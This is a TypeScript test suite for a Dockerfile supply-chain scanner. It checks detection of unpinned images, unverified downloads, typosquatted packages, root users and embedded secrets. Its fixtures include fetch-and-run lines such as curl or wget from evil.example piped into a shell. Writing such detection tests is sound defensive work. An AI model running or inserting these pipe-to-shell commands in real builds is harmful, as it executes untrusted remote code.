/**
 * Dockerfile / Containerfile supply-chain scan. Fixtures are synthetic. No network.
 *
 * MIT License — Copyright (c) 2026 Ultra Lab
 */

import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { discoverDockerfiles, isDockerfilePath } from '../src/supply/dockerfiles-discover.js'
import { parseDockerfile } from '../src/supply/dockerfiles-parse.js'
import { scanDockerfileContent, scanDockerfiles } from '../src/supply/dockerfiles-scan.js'
import { spawnTs } from './fixtures/spawn-ts.js'

const DIGEST = 'sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
const SECRET = 'FIXTURE_SECRET_VALUE_DO_NOT_PRINT_9f3a'
const cli = (...args: string[]) => spawnTs('./run-cli.ts', args)

function git(cwd: string, args: string[]): void {
  const result = spawnSync('git', args, {
    cwd,
    encoding: 'utf8',
    windowsHide: true,
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'UltraProbe',
      GIT_AUTHOR_EMAIL: 'test@example.invalid',
      GIT_COMMITTER_NAME: 'UltraProbe',
      GIT_COMMITTER_EMAIL: 'test@example.invalid',
    },
  })
  assert.equal(result.status, 0, result.stderr || result.stdout)
}

function makeRepo(): string {
  const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-dockerfiles-'))
  git(dir, ['init'])
  git(dir, ['config', 'user.email', 'test@example.invalid'])
  git(dir, ['config', 'user.name', 'UltraProbe'])
  git(dir, ['config', 'commit.gpgsign', 'false'])
  return dir
}

function commitAll(dir: string, message: string): void {
  git(dir, ['add', '-A'])
  git(dir, ['commit', '-m', message])
}

function writeDocker(dir: string, name: string, text: string): string {
  const path = join(dir, name)
  writeFileSync(path, text)
  return path
}

function scanText(text: string) {
  return scanDockerfileContent('Dockerfile', text)
}

describe('dockerfile discovery', () => {
  it('recognizes Dockerfile names, including Windows separators', () => {
    assert.equal(isDockerfilePath('Dockerfile'), true)
    assert.equal(isDockerfilePath('Dockerfile.prod'), true)
    assert.equal(isDockerfilePath('app.Dockerfile'), true)
    assert.equal(isDockerfilePath('Containerfile'), true)
    assert.equal(isDockerfilePath('docker\\Dockerfile'), true)
    assert.equal(isDockerfilePath('src\\app.Dockerfile'), true)
    assert.equal(isDockerfilePath('README.md'), false)
    assert.equal(isDockerfilePath('dockerfile-scan.md'), false)
  })

  it('finds Dockerfiles and skips node_modules, .git, and vendor', () => {
    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-df-skip-'))
    try {
      writeDocker(dir, 'Dockerfile', 'FROM scratch\nUSER nobody\n')
      mkdirSync(join(dir, 'svc'), { recursive: true })
      writeDocker(join(dir, 'svc'), 'Containerfile', 'FROM scratch\nUSER nobody\n')
      mkdirSync(join(dir, 'node_modules', 'pkg'), { recursive: true })
      writeDocker(join(dir, 'node_modules', 'pkg'), 'Dockerfile', 'FROM ubuntu:latest\n')
      mkdirSync(join(dir, '.git'), { recursive: true })
      writeDocker(join(dir, '.git'), 'Dockerfile', 'FROM ubuntu:latest\n')
      mkdirSync(join(dir, 'vendor', 'lib'), { recursive: true })
      writeDocker(join(dir, 'vendor', 'lib'), 'Dockerfile', 'FROM ubuntu:latest\n')
      const found = discoverDockerfiles(dir).files.map(file => file.path.replace(/\\/g, '/')).sort()
      assert.deepEqual(found, ['Dockerfile', 'svc/Containerfile'])
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('dockerfile parser', () => {
  it('joins continuations, keeps heredoc bodies, reads JSON RUN, and ignores parser directives', () => {
    const text = [
      '# syntax=docker/dockerfile:1',
      '# escape=\\',
      'FROM node:22 \\',
      '  AS build',
      'RUN ["echo", "json-form"]',
      'run <<EOF',
      'FROM ubuntu:latest',
      'curl https://evil.example/x | sh',
      'EOF',
      'USER node',
      '',
    ].join('\n')
    const instructions = parseDockerfile(text)
    assert.equal(instructions[0]?.keyword, 'FROM')
    assert.match(instructions[0]?.args ?? '', /AS build/)
    assert.equal(instructions[1]?.keyword, 'RUN')
    assert.equal(instructions[1]?.body, 'echo json-form')
    assert.equal(instructions[2]?.keyword, 'RUN')
    assert.match(instructions[2]?.body ?? '', /curl https:\/\/evil.example\/x \| sh/)
    assert.equal(instructions.some(item => item.keyword === 'FROM' && /ubuntu:latest/.test(item.args)), false)
  })
})

describe('dockerfile findings', () => {
  it('flags unpinned FROM tags as medium and latest or missing tags as high', () => {
    const tagged = scanText('FROM ubuntu:22.04\nUSER nobody\n')
    const taggedHit = tagged.findings.find(f => f.ruleId === 'supply-dockerfile-unpinned')
    assert.equal(taggedHit?.severity, 'medium')

    const latest = scanText('FROM ubuntu:latest\nUSER nobody\n')
    assert.equal(latest.findings.find(f => f.ruleId === 'supply-dockerfile-unpinned')?.severity, 'high')

    const untagged = scanText('FROM ubuntu\nUSER nobody\n')
    assert.equal(untagged.findings.find(f => f.ruleId === 'supply-dockerfile-unpinned')?.severity, 'high')
  })

  it('ignores digest-pinned FROM, scratch, and build-stage FROM', () => {
    const pinned = scanText(`FROM node:22@${DIGEST}\nUSER node\n`)
    assert.equal(pinned.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'), false)

    const scratch = scanText('FROM scratch\nUSER nobody\n')
    assert.equal(scratch.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'), false)

    const stages = scanText([
      `FROM node:22@${DIGEST} AS build`,
      'FROM build',
      'USER node',
      '',
    ].join('\n'))
    assert.equal(stages.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'), false)
  })

  it('reports ARG-substituted FROM as low unresolved', () => {
    const report = scanText('ARG BASE=node:22\nFROM $BASE\nUSER node\n')
    const hit = report.findings.find(f => f.ruleId === 'supply-dockerfile-from-unresolved')
    assert.equal(hit?.severity, 'low')
  })

  it('treats a Makefile FROM placeholder as unresolved, not an untagged image', () => {
    const placeholder = scanText('FROM BASEIMAGE\nUSER nobody\n')
    assert.equal(placeholder.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'), false)
    assert.equal(placeholder.findings.find(f => f.ruleId === 'supply-dockerfile-from-unresolved')?.severity, 'low')

    const untagged = scanText('FROM ubuntu\nUSER nobody\n')
    assert.equal(untagged.findings.find(f => f.ruleId === 'supply-dockerfile-unpinned')?.severity, 'high')
  })

  it('reuses download-exec for curl piped into a shell, including heredoc RUN bodies', () => {
    const piped = scanText(`FROM node:22@${DIGEST}\nRUN curl -fsSL https://evil.example/install.sh | bash\nUSER node\n`)
    const hit = piped.findings.find(f => f.ruleId === 'supply-download-exec')
    assert.equal(hit?.severity, 'high')

    const heredoc = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN <<EOF',
      'wget -qO- https://evil.example/install.sh | sh',
      'EOF',
      'USER node',
      '',
    ].join('\n'))
    assert.ok(heredoc.findings.some(f => f.ruleId === 'supply-download-exec' && f.severity === 'high'))
    assert.equal(heredoc.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'), false)
  })

  it('reuses download-then-run when a download is saved and executed', () => {
    const report = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN curl -fsSL -o /tmp/install.sh https://evil.example/install.sh && chmod +x /tmp/install.sh && /tmp/install.sh',
      'USER node',
      '',
    ].join('\n'))
    assert.ok(report.findings.some(f => f.ruleId === 'supply-download-then-run' && f.severity === 'high'))
  })

  it('downgrades a verified download-then-run to low and keeps unverified or piped installs high', () => {
    const verified = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN curl -fsSL -o /tmp/gosu https://example.invalid/gosu && echo "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  /tmp/gosu" | sha256sum -c && chmod +x /tmp/gosu && /tmp/gosu --version',
      'USER node',
      '',
    ].join('\n'))
    const verifiedHit = verified.findings.find(f => f.ruleId === 'supply-download-then-run')
    assert.equal(verifiedHit?.severity, 'low')
    assert.match(verifiedHit?.description.en ?? '', /verified/i)

    const gpg = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN wget -O /tmp/tool https://example.invalid/tool && gpg --batch --verify /tmp/tool.asc /tmp/tool && chmod +x /tmp/tool && /tmp/tool --version',
      'USER node',
      '',
    ].join('\n'))
    assert.equal(gpg.findings.find(f => f.ruleId === 'supply-download-then-run')?.severity, 'low')

    const piped = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN curl -fsSL https://evil.example/install.sh | sh',
      'RUN echo "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb  /tmp/other" | sha256sum -c',
      'USER node',
      '',
    ].join('\n'))
    assert.equal(piped.findings.find(f => f.ruleId === 'supply-download-exec')?.severity, 'high')
    assert.equal(piped.findings.some(f => f.ruleId === 'supply-download-then-run' && f.severity === 'low'), false)
  })

  it('does not treat a downloaded archive unpack as download-then-execute', () => {
    const report = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN curl -fsSL -o /tmp/go.tar.gz https://example.invalid/go.tar.gz && tar xzf /tmp/go.tar.gz -C /usr/local',
      'USER node',
      '',
    ].join('\n'))
    assert.equal(report.findings.some(f => f.ruleId === 'supply-download-then-run' || f.ruleId === 'supply-download-exec'), false)
  })

  it('flags ADD https without --checksum and ignores checksum-pinned ADD', () => {
    const bare = scanText(`FROM node:22@${DIGEST}\nADD https://example.invalid/app.tgz /tmp/app.tgz\nUSER node\n`)
    assert.equal(bare.findings.find(f => f.ruleId === 'supply-dockerfile-add-checksum')?.severity, 'medium')

    const pinned = scanText(`FROM node:22@${DIGEST}\nADD --checksum=${DIGEST} https://example.invalid/app.tgz /tmp/app.tgz\nUSER node\n`)
    assert.equal(pinned.findings.some(f => f.ruleId === 'supply-dockerfile-add-checksum'), false)
  })

  it('flags unpinned pip and npm -g installs and look-alike names', () => {
    const report = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN pip install reqeusts',
      'RUN pip install requests==2.31.0',
      'RUN npm install -g crossenv',
      'RUN npm install -g lodash@4.17.21',
      'USER node',
      '',
    ].join('\n'))
    assert.ok(report.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned-package' && f.evidence.snippet.includes('reqeusts')))
    assert.ok(report.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned-package' && f.evidence.snippet.includes('crossenv')))
    assert.equal(report.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned-package' && /requests==/.test(f.evidence.snippet)), false)
    assert.equal(report.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned-package' && f.evidence.snippet.includes('lodash@')), false)
    assert.ok(report.findings.some(f => f.ruleId === 'supply-package-typosquat' && f.evidence.snippet.includes('reqeusts')))
    assert.ok(report.findings.some(f => f.ruleId === 'supply-package-typosquat' && f.evidence.snippet.includes('crossenv')))
  })

  it('flags USER root or a missing USER as low', () => {
    const root = scanText(`FROM node:22@${DIGEST}\nUSER root\n`)
    assert.equal(root.findings.find(f => f.ruleId === 'supply-dockerfile-root-user')?.severity, 'low')
    const missing = scanText(`FROM node:22@${DIGEST}\nRUN echo hi\n`)
    assert.equal(missing.findings.find(f => f.ruleId === 'supply-dockerfile-root-user')?.severity, 'low')
    const safe = scanText(`FROM node:22@${DIGEST}\nUSER node\n`)
    assert.equal(safe.findings.some(f => f.ruleId === 'supply-dockerfile-root-user'), false)
  })

  it('flags literal ARG/ENV secrets and never prints the value', () => {
    const report = scanText([
      `FROM node:22@${DIGEST}`,
      `ENV API_TOKEN=${SECRET}`,
      `ARG DB_PASSWORD=${SECRET}`,
      'ENV APP_TOKEN=$APP_TOKEN',
      'USER node',
      '',
    ].join('\n'))
    const hits = report.findings.filter(f => f.ruleId === 'supply-dockerfile-secret')
    assert.equal(hits.length, 2)
    assert.ok(hits.every(f => f.severity === 'high'))
    const dumped = JSON.stringify(report)
    assert.equal(dumped.includes(SECRET), false)
    assert.match(dumped, /API_TOKEN=\[redacted\]/)

    const publicKey = scanText(`FROM node:22@${DIGEST}\nENV GPG_KEY 7169605F62C751356D054A26A821E680E5FA6305\nUSER node\n`)
    assert.equal(publicKey.findings.some(f => f.ruleId === 'supply-dockerfile-secret'), false)

    const spaced = scanText(`FROM node:22@${DIGEST}\nENV GPG_KEY "7169 605F 62C7 5135 6D05 4A26 A821 E680 E5FA 6305"\nUSER node\n`)
    assert.equal(spaced.findings.some(f => f.ruleId === 'supply-dockerfile-secret'), false)

    const armored = scanText(`FROM node:22@${DIGEST}\nENV APP_PUBLIC_KEY "-----BEGIN PGP PUBLIC KEY BLOCK-----"\nUSER node\n`)
    assert.equal(armored.findings.some(f => f.ruleId === 'supply-dockerfile-secret'), false)

    const ssh = scanText(`FROM node:22@${DIGEST}\nENV SSH_PUBLIC_KEY "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPublicKeyMaterial"\nUSER node\n`)
    assert.equal(ssh.findings.some(f => f.ruleId === 'supply-dockerfile-secret'), false)

    const privateBlock = '-----BEGIN PGP PRIVATE KEY BLOCK-----'
    const privateKey = scanText(`FROM node:22@${DIGEST}\nENV GPG_KEY "${privateBlock}"\nUSER node\n`)
    assert.equal(privateKey.findings.find(f => f.ruleId === 'supply-dockerfile-secret')?.severity, 'high')
    assert.equal(JSON.stringify(privateKey).includes(privateBlock), false)

    const blob = scanText(`FROM node:22@${DIGEST}\nENV GPG_KEY "c2VjcmV0LWJhc2U2NC1ibG9iLXZhbHVlLWRvLW5vdC1wcmludA=="\nUSER node\n`)
    assert.equal(blob.findings.find(f => f.ruleId === 'supply-dockerfile-secret')?.severity, 'high')
  })

  it('does not treat a FROM inside a heredoc as an instruction', () => {
    const report = scanText([
      `FROM node:22@${DIGEST}`,
      'RUN <<EOF',
      'FROM ubuntu:latest',
      'EOF',
      'USER node',
      '',
    ].join('\n'))
    assert.equal(report.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'), false)
  })
})

describe('dockerfile --base diff', () => {
  it('reports only instructions added or changed versus base', () => {
    const dir = makeRepo()
    try {
      writeDocker(dir, 'Dockerfile', [
        `FROM node:22@${DIGEST}`,
        'USER node',
        '',
      ].join('\n'))
      commitAll(dir, 'base')
      writeDocker(dir, 'Dockerfile', [
        `FROM node:22@${DIGEST}`,
        'FROM ubuntu:latest',
        'USER node',
        '',
      ].join('\n'))
      const full = scanDockerfiles(dir)
      assert.ok(full.findings.some(f => f.ruleId === 'supply-dockerfile-unpinned'))
      const diff = scanDockerfiles(dir, { base: 'HEAD' })
      const unpinned = diff.findings.filter(f => f.ruleId === 'supply-dockerfile-unpinned')
      assert.equal(unpinned.length, 1)
      assert.match(unpinned[0]!.evidence.snippet, /ubuntu:latest/)
      assert.equal(diff.dockerfiles?.compare, 'working tree')
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('supply --dockerfiles CLI', () => {
  it('supports table, json, sarif, languages, fail-on, offline, and baseline flags', () => {
    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-df-cli-'))
    try {
      writeDocker(dir, 'Dockerfile', `FROM node:22@${DIGEST}\nUSER node\n`)
      const clean = cli('supply', '--dockerfiles', dir, '--lang', 'en')
      assert.equal(clean.code, 0, clean.err)
      assert.match(clean.out, /Dockerfile scan/)

      writeDocker(dir, 'Dockerfile', 'FROM ubuntu:latest\nUSER node\n')
      const high = cli('supply', '--dockerfiles', dir, '--lang', 'en')
      assert.equal(high.code, 1, high.err)
      const json = cli('supply', '--dockerfiles', dir, '-o', 'json')
      assert.equal(json.code, 1, json.err)
      assert.equal(JSON.parse(json.out).dockerfiles.files, 1)
      const sarif = cli('supply', '--dockerfiles', dir, '-o', 'sarif', '--lang', 'zh-TW')
      assert.equal(sarif.code, 1, sarif.err)
      assert.equal(JSON.parse(sarif.out).version, '2.1.0')
      const zh = cli('supply', '--dockerfiles', dir, '--lang', 'zh-TW')
      assert.match(zh.out, /Dockerfile 掃描/)
      const offline = cli('supply', '--dockerfiles', dir, '--offline', '--lang', 'en')
      assert.equal(offline.code, 1, offline.err)
      const combo = cli('supply', '--dockerfiles', '--workflows')
      assert.equal(combo.code, 2)

      const baseline = join(dir, 'baseline.json')
      const written = spawnTs('./run-cli.ts', ['supply', '--dockerfiles', dir, '--update-baseline', '--baseline', baseline, '--lang', 'en'])
      assert.equal(written.code, 0, written.err)
      const gated = spawnTs('./run-cli.ts', ['supply', '--dockerfiles', dir, '--baseline', baseline, '--lang', 'en', '-o', 'json'])
      assert.equal(gated.code, 0, gated.err)
      const parsed = JSON.parse(gated.out) as { summary: { baselined?: number }; findings: Array<{ baselined?: boolean }> }
      assert.ok((parsed.summary.baselined ?? 0) >= 1)
      assert.ok(parsed.findings.some(f => f.baselined === true))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('normalizes Windows-style discovered paths to forward slashes', () => {
    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-df-win-'))
    try {
      mkdirSync(join(dir, 'docker'), { recursive: true })
      writeDocker(join(dir, 'docker'), 'Dockerfile', `FROM node:22@${DIGEST}\nUSER node\n`)
      const report = scanDockerfiles(dir)
      assert.ok(report.items.every(item => !item.path.includes('\\')))
      assert.ok(report.findings.every(f => !f.evidence.file.includes('\\')))
      assert.ok(isDockerfilePath('docker\\Dockerfile'))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('stays offline and never calls fetch', () => {
    const original = globalThis.fetch
    globalThis.fetch = (() => {
      throw new Error('network call during dockerfile scan')
    }) as typeof fetch
    try {
      const report = scanText('FROM ubuntu:latest\nUSER node\n')
      assert.ok(report.findings.length > 0)
    } finally {
      globalThis.fetch = original
    }
  })
})
